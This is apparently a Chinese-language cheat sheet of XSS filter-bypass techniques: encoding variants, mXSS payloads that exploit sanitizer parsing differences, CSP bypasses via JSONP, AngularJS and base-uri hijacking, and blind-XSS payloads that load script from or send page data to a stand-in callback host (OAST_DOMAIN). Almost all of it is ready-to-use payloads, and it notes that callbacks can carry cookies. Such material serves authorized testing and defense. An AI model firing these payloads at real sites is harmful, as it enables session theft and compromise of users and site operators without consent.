# 绕过

## 编码变体

| 场景 | 变体 |
| --- | --- |
| 关键字过滤 | `<ScRiPt>`、`<scr<script>ipt>` |
| 空格过滤 | `/**/`、`%09`、`%0a`、`%0d` |
| 括号过滤 | `alert\`1\``、`onerror=eval(atob('…'))` |
| 引号过滤 | 用模板字符串、反引号、`String.fromCharCode` |
| 事件名过滤 | `onpointerover`、`onanimationstart`、`ontoggle` |
| `alert` 被拦 | `confirm`、`prompt`、`print`、`console.log`、DOM 改写 |
| `http` 被拦 | 协议相对 `//OAST_DOMAIN` |

## mXSS 与 sanitizer

浏览器解析与 sanitizer 解析不一致的地方：

- 命名空间：`<svg><style><img src=x onerror=alert(1)>` 在 SVG 内的 style 解析不同
- 注释：`<!--><img src=x onerror=alert(1)>-->`
- 标签闭合：`<noscript><p title="</noscript><img src=x onerror=alert(1)>">`
- 二次渲染：先存 `&lt;img src=x onerror=alert(1)&gt;`，页面再 `innerHTML` 赋值时被解码执行

DOMPurify 版本敏感：先抓页面里的版本号（`dompurify.min.js` 路径或 source map），再查对应版本公告。

## CSP

- `script-src 'self'` + 存在 JSONP 端点 → `<script src=/jsonp?callback=alert(1)>`
- `script-src` 允许 CDN → 找该 CDN 上可控内容的路径（AngularJS 库 + `ng-app` 表达式注入）
- `unsafe-inline` 缺失但 `nonce` 可预测/可注入 → 用 nonce 重放
- `base-uri` 未限制 → `<base href=//OAST_DOMAIN/>` 劫持相对路径脚本

```bash
curl -sS -D - https://TARGET/ -o /dev/null | grep -i 'content-security-policy'
```

## 盲 XSS

- 载荷：`<script src=//OAST_DOMAIN/x.js></script>` 或 `fetch('//OAST_DOMAIN/'+document.domain)`
- 进入点：反馈、工单、客服备注、UA、Referer、文件名字段
- 判定：OAST 回连 = 后台有人打开了页面；回连携带的 URL/Cookie 决定危害等级

## 自检

改完一个变体，用同一位置再发一次原始载荷作对照：原始被拦、变体通过，才说明是绕过而不是环境变化。
